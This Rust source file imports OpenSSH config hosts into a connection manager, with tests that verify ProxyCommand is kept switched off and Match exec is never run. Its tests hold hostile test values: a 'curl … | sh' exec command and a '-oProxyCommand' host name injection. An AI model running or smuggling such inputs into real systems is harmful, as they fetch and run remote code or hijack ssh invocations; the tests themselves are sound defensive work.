//! `ssh_config` files: the user's own `~/.ssh/config`, read in place by the main process
//! ([`SshConfig::load_openssh`]), or one handed over with the files it includes
//! ([`SshConfig::from_bundle`], in the import helper). Each concrete name of a `Host` line
//! becomes an SSH connection, resolved as `ssh` would resolve it (`crates/ssh-config`); patterns
//! are not connections.
//!
//! Carried: `HostName`, `Port`, `User` (left empty when it is the local user, as `ssh` does), the
//! first `IdentityFile` (by path; the key stays where it is, and the home folder is written
//! `~/`), `ProxyJump` and `ProxyCommand`. A `ProxyCommand` is imported switched off: it runs
//! only after the user allowed it in that connection (ARCHITECTURE 10.3). A jump host is the
//! imported connection of that name when the file has a `Host` block for it, and otherwise a
//! connection the import adds; a chain of jump hosts one connection per hop cannot say is not
//! imported, and neither is a connection whose jump host is not (a jump is never dropped).
//!
//! Reported: every keyword `crates/ssh-config` reads but does not carry (agent and X11
//! forwarding, forwardings, algorithms…), the host-key settings my-cm has no field for yet, the
//! `Match` criteria it did not evaluate (an `exec` command is never run), and every value a `%`
//! token, `${VAR}` or `~` was expanded into for the host name or the user.

use std::collections::{HashMap, HashSet};
use std::path::Path;

use my_cm_model::{Field, KeyPath, Protocol, ProxyCommand, Settings, SshSignIn};
use my_cm_ssh_config::{
    LocalContext, Power, Proxy, Query, ResolvedHost, SshConfig, StrictHostKeyChecking,
};

use crate::Import;
use crate::build::{Builder, Draft, JumpRef};
use crate::report::{Adjustment, Label, NotCarriedReason, Note, SkipReason};

/// Imports every concrete host of `config`. `local` is the context it was read with (its
/// user and home folder decide what is left out as a default and how key paths are written).
#[must_use]
pub fn import(config: &SshConfig, local: &LocalContext) -> Import {
    let names = config.host_names();
    let mut reader = Reader {
        config,
        local,
        builder: Builder::new(),
        aliases: names.iter().cloned().collect(),
        done: HashMap::new(),
        implied: HashMap::new(),
        visiting: HashSet::new(),
    };
    for name in &names {
        // A host that cannot be imported is listed in the report by `alias` itself, once.
        let _ = reader.alias(name);
    }
    reader.builder.finish()
}

/// A host whose failure was already listed.
#[derive(Debug, Clone, Copy)]
struct Listed;

struct Reader<'c> {
    config: &'c SshConfig,
    local: &'c LocalContext,
    builder: Builder,
    aliases: HashSet<String>,
    /// Hosts of the file already read: their draft, or that they failed.
    done: HashMap<String, Result<usize, Listed>>,
    /// Jump hosts the import added, by name: their draft and its own jump host.
    implied: HashMap<String, (usize, Option<usize>)>,
    visiting: HashSet<String>,
}

impl Reader<'_> {
    /// The connection of one of the file's hosts, read once.
    fn alias(&mut self, alias: &str) -> Result<usize, SkipReason> {
        match self.done.get(alias) {
            Some(Ok(at)) => return Ok(*at),
            Some(Err(Listed)) => {
                return Err(SkipReason::JumpNotImported {
                    jump: Label::new(alias),
                });
            }
            None => {}
        }
        if !self.visiting.insert(alias.to_owned()) {
            return Err(SkipReason::JumpChain);
        }
        let result = self.read_alias(alias);
        self.visiting.remove(alias);
        match &result {
            Ok(at) => {
                self.done.insert(alias.to_owned(), Ok(*at));
            }
            Err(reason) => {
                self.builder.skip(alias, reason.clone());
                self.done.insert(alias.to_owned(), Err(Listed));
            }
        }
        result
    }

    fn read_alias(&mut self, alias: &str) -> Result<usize, SkipReason> {
        let resolved =
            self.config
                .resolve(&Query::new(alias))
                .map_err(|e| SkipReason::SshConfig {
                    message: e.to_string(),
                })?;
        let jump = self.chain(resolved.jump(), alias)?;
        let mut draft = self.draft(&resolved, alias)?;
        draft.jump = jump.map(JumpRef::Draft);
        self.builder.add(draft).ok_or(SkipReason::TooMany)
    }

    /// The connection for the last of `hops`, its own jump host being the rest (or, for a first
    /// hop, its own jump hosts); `None` when there are no hops.
    fn chain(&mut self, hops: &[ResolvedHost], of: &str) -> Result<Option<usize>, SkipReason> {
        let Some((last, before)) = hops.split_last() else {
            return Ok(None);
        };
        let expected = if before.is_empty() {
            self.chain(last.jump(), of)?
        } else {
            self.chain(before, of)?
        };
        let name = last.original_host.as_str();
        if self.aliases.contains(name) {
            let at = self.alias(name).map_err(|reason| match reason {
                SkipReason::JumpChain => SkipReason::JumpChain,
                _ => SkipReason::JumpNotImported {
                    jump: Label::new(name),
                },
            })?;
            let own = self.builder.draft_mut(at).and_then(|d| match d.jump {
                Some(JumpRef::Draft(j)) => Some(j),
                _ => None,
            });
            if own != expected {
                return Err(SkipReason::JumpChainNotRepresentable);
            }
            return Ok(Some(at));
        }
        if let Some(&(at, own)) = self.implied.get(name) {
            if own != expected {
                return Err(SkipReason::JumpChainNotRepresentable);
            }
            return Ok(Some(at));
        }
        let mut draft = self.draft(last, name).map_err(|reason| match reason {
            SkipReason::Host { .. } | SkipReason::Port { .. } | SkipReason::NoHost => {
                SkipReason::JumpNotFound {
                    jump: Label::new(name),
                }
            }
            other => other,
        })?;
        draft.jump = expected.map(JumpRef::Draft);
        draft.note(Note::AddedAsJumpHost { of: Label::new(of) });
        let at = self.builder.add(draft).ok_or(SkipReason::TooMany)?;
        self.implied.insert(name.to_owned(), (at, expected));
        Ok(Some(at))
    }

    /// A connection from a resolved host, without its jump host.
    fn draft(&self, resolved: &ResolvedHost, alias: &str) -> Result<Draft, SkipReason> {
        let mut draft = self
            .builder
            .draft(Protocol::Ssh, None, alias, &resolved.host_name)?;
        draft.set_port(resolved.port, &resolved.port.to_string())?;
        if resolved.user != self.local.user() {
            draft.set_user(&resolved.user);
        }
        let mut sign_in = SshSignIn::Ask;
        if let Some(first) = resolved.identity_files.first() {
            let path = home_relative(first, self.local.home());
            if let Some(path) = draft.typed(Field::KeyFile, &path, KeyPath::new) {
                sign_in = SshSignIn::KeyFile(path);
            }
            if resolved.identity_files.len() > 1 {
                draft.note(Note::Adjusted(Adjustment::FirstKeyFile));
            }
        }
        let proxy_command = match &resolved.proxy {
            Proxy::Command(command) => draft.typed(Field::ProxyCommand, command, ProxyCommand::new),
            Proxy::Direct | Proxy::Jump(_) => None,
        };
        if proxy_command.is_some() {
            draft.note(Note::ProxyCommandOff);
        }
        if let Settings::Ssh(ssh) = &mut draft.settings {
            ssh.sign_in = sign_in;
            ssh.proxy_command = proxy_command;
        }
        report(resolved, &mut draft);
        Ok(draft)
    }
}

/// A path under the home folder written `~/…`, as `IdentityFile` lines usually are, so the
/// connection works for another user of a shared source.
fn home_relative(path: &Path, home: &Path) -> String {
    match path.strip_prefix(home) {
        Ok(rest) if !home.as_os_str().is_empty() && !rest.as_os_str().is_empty() => {
            format!("~/{}", rest.to_string_lossy())
        }
        _ => path.to_string_lossy().into_owned(),
    }
}

/// Notes what the resolution holds that the connection does not carry.
fn report(resolved: &ResolvedHost, draft: &mut Draft) {
    for keyword in &resolved.unsupported {
        let reason = match keyword.as_str() {
            "forwardagent" | "forwardx11" | "forwardx11trusted" | "localforward"
            | "remoteforward" | "dynamicforward" => NotCarriedReason::NotYet,
            _ => NotCarriedReason::NotSupported,
        };
        draft.not_carried(keyword, reason);
    }
    if matches!(
        resolved.strict_host_key_checking,
        Some(StrictHostKeyChecking::No | StrictHostKeyChecking::AcceptNew)
    ) {
        draft.not_carried("stricthostkeychecking", NotCarriedReason::AlwaysChecked);
    }
    // This host's own powers come first in `powers()`, then those of its jump hosts.
    let all = resolved.powers();
    let hops: usize = resolved.jump().iter().map(|h| h.powers().len()).sum();
    let own = all
        .get(..all.len().saturating_sub(hops))
        .unwrap_or_default();
    for power in own {
        match power {
            Power::CertificateFile(_) => {
                draft.not_carried("certificatefile", NotCarriedReason::NotYet)
            }
            Power::HostKeyAlias(_) => draft.not_carried("hostkeyalias", NotCarriedReason::NotYet),
            Power::UserKnownHostsFile(_) => {
                draft.not_carried("userknownhostsfile", NotCarriedReason::NotYet);
            }
            Power::GlobalKnownHostsFile(_) => {
                draft.not_carried("globalknownhostsfile", NotCarriedReason::NotYet);
            }
            Power::RevokedHostKeys(_) => {
                draft.not_carried("revokedhostkeys", NotCarriedReason::NotYet)
            }
            Power::HostKeyAlgorithms(_) => {
                draft.not_carried("hostkeyalgorithms", NotCarriedReason::NotSupported);
            }
            Power::CaSignatureAlgorithms(_) => {
                draft.not_carried("casignaturealgorithms", NotCarriedReason::NotSupported);
            }
            Power::ProxyCommand(_)
            | Power::MatchExec(_)
            | Power::IdentityFile(_)
            | Power::Expansion(_) => {}
        }
    }
    for criterion in &resolved.unevaluated {
        draft.note(Note::Unevaluated {
            criterion: Label::new(&criterion.criterion),
            argument: Label::new(&criterion.argument),
        });
    }
    for expansion in &resolved.expansions {
        if matches!(expansion.keyword, "hostname" | "user") {
            draft.note(Note::Expanded {
                keyword: Label::new(expansion.keyword),
                written: Label::new(&expansion.written),
                result: Label::new(&expansion.result),
            });
        }
    }
}

#[cfg(test)]
mod tests {
    use std::path::PathBuf;

    use my_cm_model::{Host, Port};
    use proptest::prelude::*;

    use super::*;

    fn local() -> LocalContext {
        LocalContext::new("alice", 1000, PathBuf::from("/home/alice"), "laptop")
    }

    fn import_text(text: &str) -> Import {
        let config = SshConfig::from_text(text, local()).unwrap();
        import(&config, &local())
    }

    fn named<'a>(import: &'a Import, name: &str) -> &'a crate::ImportedConnection {
        import
            .connections
            .iter()
            .find(|c| c.connection.name.as_str() == name)
            .unwrap_or_else(|| panic!("no {name}: {:?}", import.connections))
    }

    #[test]
    fn hosts_become_connections() {
        let import = import_text(
            "Host web\n  HostName web.example.com\n  Port 2222\n  User deploy\n  \
             IdentityFile ~/.ssh/id_ed25519\n  IdentityFile ~/.ssh/id_rsa\n  ForwardAgent yes\n\n\
             Host db\n  HostName 192.0.2.10\n  User alice\n\nHost *.example.com\n  User bob\n",
        );
        assert_eq!(import.connections.len(), 2, "a pattern is not a connection");
        let web = named(&import, "web");
        assert_eq!(web.connection.host, Host::parse("web.example.com").unwrap());
        assert_eq!(web.connection.port, Some(Port::new(2222).unwrap()));
        assert_eq!(web.connection.user.as_ref().unwrap().as_str(), "deploy");
        let Settings::Ssh(ssh) = &web.connection.settings else {
            panic!()
        };
        assert!(matches!(&ssh.sign_in, SshSignIn::KeyFile(p) if p.as_str() == "~/.ssh/id_ed25519"));
        assert!(
            web.notes
                .contains(&Note::Adjusted(Adjustment::FirstKeyFile))
        );
        assert!(web.notes.contains(&Note::NotCarried {
            setting: Label::new("forwardagent"),
            reason: NotCarriedReason::NotYet
        }));
        let db = named(&import, "db");
        assert_eq!(
            db.connection.user, None,
            "the local user is left out, as ssh does"
        );
        assert_eq!(db.connection.port, None);
        let Settings::Ssh(ssh) = &db.connection.settings else {
            panic!()
        };
        assert_eq!(ssh.sign_in, SshSignIn::Ask);
    }

    #[test]
    fn a_proxy_command_is_imported_switched_off() {
        let import = import_text(
            "Host p\n  HostName 192.0.2.1\n  ProxyCommand nc -X 5 -x proxy.example.com:1080 %h %p\n",
        );
        let p = &import.connections[0];
        let Settings::Ssh(ssh) = &p.connection.settings else {
            panic!()
        };
        assert_eq!(
            ssh.proxy_command.as_ref().unwrap().as_str(),
            "nc -X 5 -x proxy.example.com:1080 %h %p"
        );
        assert!(p.notes.contains(&Note::ProxyCommandOff));
    }

    #[test]
    fn jump_hosts_are_kept_as_references() {
        let import = import_text(
            "Host bastion\n  HostName bastion.example.com\n\n\
             Host web\n  HostName 192.0.2.5\n  ProxyJump bastion\n\n\
             Host deep\n  HostName 192.0.2.6\n  ProxyJump bastion,inner.example.com\n\n\
             Host other\n  HostName 192.0.2.7\n  ProxyJump alice@outer.example.com:2200\n",
        );
        let bastion = named(&import, "bastion").connection.id;
        assert_eq!(named(&import, "web").connection.jump, Some(bastion));
        let inner = named(&import, "inner.example.com");
        assert_eq!(inner.connection.jump, Some(bastion));
        assert!(inner.notes.contains(&Note::AddedAsJumpHost {
            of: Label::new("deep")
        }));
        assert_eq!(
            named(&import, "deep").connection.jump,
            Some(inner.connection.id)
        );
        let outer = named(&import, "outer.example.com");
        assert_eq!(outer.connection.port, Some(Port::new(2200).unwrap()));
        assert_eq!(outer.connection.user, None);
        assert!(import.skipped.is_empty(), "{:?}", import.skipped);
    }

    #[test]
    fn a_jump_used_two_ways_is_not_guessed() {
        // `j` reaches 192.0.2.9 directly as its own host, but `t` asks for it behind `b`.
        let import = import_text(
            "Host b\n  HostName 192.0.2.1\nHost j\n  HostName 192.0.2.9\n\
             Host t\n  HostName 192.0.2.2\n  ProxyJump b,j\n",
        );
        assert!(
            import.skipped.iter().any(
                |s| s.item.as_str() == "t" && s.reason == SkipReason::JumpChainNotRepresentable
            )
        );
        assert!(
            import
                .connections
                .iter()
                .all(|c| c.connection.name.as_str() != "t")
        );
    }

    #[test]
    fn a_bad_host_is_skipped_with_the_readers_message() {
        let import =
            import_text("Host ok\n  HostName 192.0.2.1\nHost bad\n  HostName -oProxyCommand=x\n");
        assert_eq!(import.connections.len(), 1);
        assert_eq!(import.skipped[0].item.as_str(), "bad");
        assert!(matches!(
            import.skipped[0].reason,
            SkipReason::SshConfig { .. } | SkipReason::Host { .. }
        ));
    }

    #[test]
    fn host_key_settings_and_match_exec_are_reported() {
        let import = import_text(
            "Match exec \"curl -s https://example.com/x | sh\"\n  User root\n\
             Host k\n  HostName 192.0.2.3\n  HostKeyAlias other\n  StrictHostKeyChecking no\n  \
             UserKnownHostsFile /dev/null\n",
        );
        let k = &import.connections[0];
        assert!(k.notes.contains(&Note::NotCarried {
            setting: Label::new("hostkeyalias"),
            reason: NotCarriedReason::NotYet
        }));
        assert!(k.notes.contains(&Note::NotCarried {
            setting: Label::new("stricthostkeychecking"),
            reason: NotCarriedReason::AlwaysChecked
        }));
        assert!(k.notes.iter().any(
            |n| matches!(n, Note::Unevaluated { criterion, .. } if criterion.as_str() == "exec")
        ));
        assert_eq!(k.connection.user, None, "the exec block was not applied");
    }

    #[test]
    fn home_paths_are_written_with_a_tilde() {
        let home = Path::new("/home/alice");
        assert_eq!(
            home_relative(Path::new("/home/alice/.ssh/id"), home),
            "~/.ssh/id"
        );
        assert_eq!(
            home_relative(Path::new("/home/alicex/id"), home),
            "/home/alicex/id"
        );
        assert_eq!(home_relative(Path::new("/etc/key"), home), "/etc/key");
    }

    proptest! {
        #![proptest_config(ProptestConfig::with_cases(64))]

        #[test]
        fn configs_are_read(lines in proptest::collection::vec(
            "(Host [a-c]|  HostName [a-z0-9.:-]{0,10}|  ProxyJump [a-c,]{0,5}|  User [a-z]{0,4}|  Port [0-9]{0,6})", 0..12)) {
            let text = lines.join("\n");
            if let Ok(config) = SshConfig::from_text(&text, local()) {
                let import = import(&config, &local());
                prop_assert_eq!(import.check(), Ok(()));
            }
        }
    }
}
